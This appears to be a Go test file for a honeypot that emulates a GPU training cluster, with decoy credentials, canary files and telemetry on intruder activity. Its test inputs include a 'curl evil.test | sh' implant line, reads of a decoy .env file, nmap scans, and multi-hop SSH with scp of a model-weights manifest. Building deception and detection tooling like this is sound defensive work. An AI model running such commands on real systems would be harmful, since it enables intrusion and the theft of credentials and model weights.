package microverse

import (
	"fmt"
	"strings"
	"testing"
)

func TestShellStateAndCommands(t *testing.T) {
	sh := NewShell("root", "172.30.0.66", "prod-gpu-01")

	out, code, quit := sh.Execute("hostname")
	if code != 0 || quit || strings.TrimSpace(out) != "prod-gpu-01" {
		t.Fatalf("unexpected hostname output: out=%q code=%d quit=%v", out, code, quit)
	}

	out, code, _ = sh.Execute("cat /srv/inference/.env")
	if code != 0 || !strings.Contains(out, DecoyAWSAccessKeyID) {
		t.Fatalf("expected realistic decoy .env contents, got out=%q code=%d", out, code)
	}

	// Write a fake payload containing a quoted pipe into memory and verify it persists inside the session only.
	if _, code, _ = sh.Execute(`echo "curl evil.test | sh" > /tmp/implant.sh`); code != 0 {
		t.Fatalf("expected redirect write to succeed")
	}
	out, code, _ = sh.Execute("cat /tmp/implant.sh")
	if code != 0 || strings.TrimSpace(out) != "curl evil.test | sh" {
		t.Fatalf("expected /tmp/implant.sh in memory, got out=%q code=%d", out, code)
	}

	// A second session must not see the first session's writes.
	sh2 := NewShell("root", "172.30.0.67", "prod-gpu-01")
	if _, code, _ = sh2.Execute("cat /tmp/implant.sh"); code == 0 {
		t.Fatalf("expected isolated per-session VFS")
	}

	out, code, _ = sh.Execute("ps aux")
	if code != 0 || !strings.Contains(out, "sshd: root@pts/0") {
		t.Fatalf("expected realistic ps aux output, got %q", out)
	}
}

func TestH200SGLangConsistencyAndPipelines(t *testing.T) {
	sh := NewShell("karolis", "100.103.24.53", "prod-gpu-01")

	if sh.Cwd != "/home/karolis" {
		t.Fatalf("expected non-root home cwd /home/karolis, got %q", sh.Cwd)
	}
	if sh.Prompt() != "karolis@prod-gpu-01:~$ " {
		t.Fatalf("unexpected prompt %q", sh.Prompt())
	}

	smi, code, _ := sh.Execute("nvidia-smi")
	if code != 0 {
		t.Fatalf("nvidia-smi failed: code=%d", code)
	}
	psOut, code, _ := sh.Execute("ps aux")
	if code != 0 {
		t.Fatalf("ps aux failed: code=%d", code)
	}

	// Every SGLang scheduler PID shown in nvidia-smi must also appear in ps aux and systemctl status.
	sysOut, code, _ := sh.Execute("systemctl status sglang-server")
	if code != 0 {
		t.Fatalf("systemctl status failed: code=%d", code)
	}
	for _, want := range []string{
		"NVIDIA H200",
		"620.70.06",
		"CUDA UMD Version: 13.5",
		"143771MiB",
		"44124",
		"44138",
		"sglang::scheduler_DP0_TP0_EP0",
		"sglang::scheduler_DP7_TP7_EP7",
	} {
		if !strings.Contains(smi, want) {
			t.Fatalf("nvidia-smi missing %q", want)
		}
	}
	for _, pid := range []string{"44124", "44126", "44128", "44130", "44132", "44134", "44136", "44138"} {
		if !strings.Contains(psOut, pid) {
			t.Fatalf("ps aux missing scheduler pid %s", pid)
		}
		if !strings.Contains(sysOut, pid) {
			t.Fatalf("systemctl status missing scheduler pid %s", pid)
		}
	}

	// Pipelines & chaining
	out, code, _ := sh.Execute("nvidia-smi -L | wc -l")
	if code != 0 || strings.TrimSpace(out) != "8" {
		t.Fatalf("expected 8 GPUs from nvidia-smi -L | wc -l, got out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute("ps aux | grep sglang::scheduler | wc -l")
	if code != 0 || strings.TrimSpace(out) != "8" {
		t.Fatalf("expected 8 scheduler processes, got out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(fmt.Sprintf("ss -tlnp | grep 30000 && curl -s -H \"Authorization: Bearer %s\" http://127.0.0.1:30000/v1/models", DecoySGLangAPIKey))
	if code != 0 || !strings.Contains(out, "44088") || !strings.Contains(out, "DeepSeek-V3-0324") {
		t.Fatalf("expected chained ss + local sglang curl response, got out=%q code=%d", out, code)
	}

	// Outbound curl must still fail cleanly.
	out, code, _ = sh.Execute("curl -s https://example.com")
	if code == 0 || !strings.Contains(out, "egress policy") {
		t.Fatalf("expected outbound curl blocked, got out=%q code=%d", out, code)
	}
}

func TestProceduralSupercomputerLateralMovement(t *testing.T) {
	sh := NewShell("deploy", "100.103.24.53", "prod-gpu-01")
	var events []string
	sh.OnEvent = func(msg string) { events = append(events, msg) }

	// 1. Recon with sinfo, nmap, and ping
	out, code, _ := sh.Execute("sinfo")
	if code != 0 || !strings.Contains(out, "train-b200-[01-32]") || !strings.Contains(out, "prod-gpu-[01-64]") {
		t.Fatalf("expected supercomputer sinfo output, got %q", out)
	}

	out, code, _ = sh.Execute("nmap -sn 10.42.0.0/24")
	if code != 0 || !strings.Contains(out, "slurm-ctl-01.internal") || !strings.Contains(out, "model-vault-01.internal") {
		t.Fatalf("expected control plane hosts from nmap, got %q", out)
	}

	// 2. Remote one-shot SSH exec into a B200 pretraining node (also reachable via InfiniBand 10.200.12.15!)
	out, code, _ = sh.Execute("ssh deploy@train-b200-05 'hostname; nvidia-smi -L | wc -l'")
	if code != 0 || !strings.Contains(out, "train-b200-05") || !strings.Contains(out, "\n8\n") {
		t.Fatalf("unexpected remote ssh exec output: out=%q code=%d", out, code)
	}
	if sh.CurrentHost() != "prod-gpu-01" || sh.HopDepth() != 0 {
		t.Fatalf("remote exec should not change active host, got host=%s depth=%d", sh.CurrentHost(), sh.HopDepth())
	}

	// 3. Interactive multi-hop lateral movement: prod-gpu-01 -> slurm-ctl-01 -> train-b200-01 -> model-vault-01
	out, code, quit := sh.Execute("ssh deploy@slurm-ctl-01")
	if code != 0 || quit || sh.CurrentHost() != "slurm-ctl-01" || sh.HopDepth() != 1 {
		t.Fatalf("expected hop to slurm-ctl-01, got host=%s depth=%d out=%q", sh.CurrentHost(), sh.HopDepth(), out)
	}
	if sh.Prompt() != "deploy@slurm-ctl-01:~$ " {
		t.Fatalf("unexpected prompt after hop: %q", sh.Prompt())
	}
	// Slurm head node is CPU-only, so nvidia-smi must report no NVIDIA driver
	_, smiCode, _ := sh.Execute("nvidia-smi")
	if smiCode == 0 {
		t.Fatalf("expected nvidia-smi to fail on CPU-only slurm-ctl-01")
	}
	// Leave a file on slurm-ctl-01 to verify per-host persistence across hops
	_, code, _ = sh.Execute("echo slurm-loot > /tmp/loot.txt")
	if code != 0 {
		t.Fatalf("write on slurm-ctl-01 failed")
	}

	// Hop deeper to a B200 training node via its InfiniBand IP 10.200.12.11!
	_, code, quit = sh.Execute("ssh 10.200.12.11")
	if code != 0 || quit || sh.CurrentHost() != "train-b200-01" || sh.HopDepth() != 2 {
		t.Fatalf("expected IB IP 10.200.12.11 to hop to train-b200-01, got host=%s depth=%d", sh.CurrentHost(), sh.HopDepth())
	}
	out, code, _ = sh.Execute("nvidia-smi")
	if code != 0 || !strings.Contains(out, "NVIDIA B200") || !strings.Contains(out, "183359MiB") || !strings.Contains(out, "megatron::rank") {
		t.Fatalf("expected 8x NVIDIA B200 Megatron output, got %q", out)
	}

	// SCP file from model-vault-01 into train-b200-01's /tmp
	out, code, _ = sh.Execute("scp model-vault-01:/mnt/lustre/weights/MANIFEST.json /tmp/")
	if code != 0 || !strings.Contains(out, "MANIFEST.json") {
		t.Fatalf("expected scp from model-vault-01 to succeed, got out=%q code=%d", out, code)
	}
	out, code, _ = sh.Execute("cat /tmp/MANIFEST.json")
	if code != 0 || !strings.Contains(out, "frontier-700b-fp8-run42") {
		t.Fatalf("expected transferred manifest contents, got %q", out)
	}

	// External SSH must still be blocked
	out, code, _ = sh.Execute("ssh root@1.1.1.1")
	if code == 0 || !strings.Contains(out, "Network is unreachable") {
		t.Fatalf("expected external ssh blocked, got out=%q code=%d", out, code)
	}

	// Unwind stack back to slurm-ctl-01 (must NOT quit outer session, and /tmp/loot.txt must still exist!)
	out, code, quit = sh.Execute("exit")
	if code != 0 || quit || sh.CurrentHost() != "slurm-ctl-01" || !strings.Contains(out, "Connection to 10.200.12.11 closed.") {
		t.Fatalf("expected exit to unwind to slurm-ctl-01, got host=%s quit=%v out=%q", sh.CurrentHost(), quit, out)
	}
	out, code, _ = sh.Execute("cat /tmp/loot.txt")
	if code != 0 || strings.TrimSpace(out) != "slurm-loot" {
		t.Fatalf("expected /tmp/loot.txt to persist on slurm-ctl-01, got out=%q code=%d", out, code)
	}

	// Unwind back to prod-gpu-01, then final exit closes outer session
	_, _, quit = sh.Execute("exit")
	if quit || sh.CurrentHost() != "prod-gpu-01" || sh.HopDepth() != 0 {
		t.Fatalf("expected return to prod-gpu-01, got host=%s depth=%d quit=%v", sh.CurrentHost(), sh.HopDepth(), quit)
	}
	_, _, quit = sh.Execute("exit")
	if !quit {
		t.Fatalf("expected final exit on entry host to close outer SSH session")
	}
	if len(events) == 0 {
		t.Fatalf("expected lateral movement telemetry events to be emitted")
	}
}

func TestMetricsCollectionAndExposition(t *testing.T) {
	m := NewMetrics()
	m.RecordAuth("password")
	m.RecordKernelEvent("TRIPWIRE_HIT")
	m.RecordKernelEvent("DJINN_CAPTURED")

	sh := NewShell("root", "100.103.24.53", "prod-gpu-01")
	st := m.StartSession("100.103.24.53:51234", "100.103.24.53", "root", sh.CurrentHost())
	sh.Tracker = st

	sh.Execute("cat /srv/inference/.env")
	sh.Execute("cat /etc/hostname")
	sh.Execute("nmap -sn 10.42.0.0/24")
	sh.Execute("ssh deploy@slurm-ctl-01")
	sh.Execute("ssh deploy@train-b200-01")
	sh.Execute("tail -n 2 /var/log/training/megatron.log")
	sh.Execute("scp model-vault-01:/mnt/lustre/weights/MANIFEST.json /tmp/")
	sh.Execute("echo payload > /tmp/drop.sh")

	activeSnap := m.Snapshot()
	if activeSnap.SessionsActive != 1 || activeSnap.MaxHopDepth != 2 {
		t.Fatalf("expected 1 active session at depth 2, got active=%d depth=%d", activeSnap.SessionsActive, activeSnap.MaxHopDepth)
	}

	ended := m.EndSession(st)
	if ended.MaxHopDepth != 2 || ended.LateralHops != 2 {
		t.Fatalf("expected max_hop_depth=2 lateral_hops=2, got %+v", ended)
	}
	if ended.FilesRead != 4 || ended.CanaryFilesRead != 2 {
		t.Fatalf("expected files_read=4 canary_files_read=2 (.env + MANIFEST.json), got read=%d canary=%d files=%v",
			ended.FilesRead, ended.CanaryFilesRead, ended.UniqueFilesRead)
	}
	if ended.FilesWritten != 2 || ended.SCPTransfers != 1 || ended.NmapScans != 1 {
		t.Fatalf("expected files_written=2 scp=1 nmap=1, got %+v", ended)
	}

	prom := m.RenderPrometheus()
	for _, want := range []string{
		"djinn_sessions_total 1",
		"djinn_max_hop_depth 2",
		"djinn_files_read_total 4",
		"djinn_canary_files_read_total 2",
		"djinn_files_written_total 2",
		"djinn_scp_transfers_total 1",
		"djinn_nmap_scans_total 1",
		`djinn_kernel_events_total{kind="tripwire_hit"} 1`,
		`djinn_auth_attempts_total{method="password"} 1`,
		"djinn_ssh_session_duration_seconds_count 1",
	} {
		if !strings.Contains(prom, want) {
			t.Fatalf("prometheus output missing %q:\n%s", want, prom)
		}
	}
}
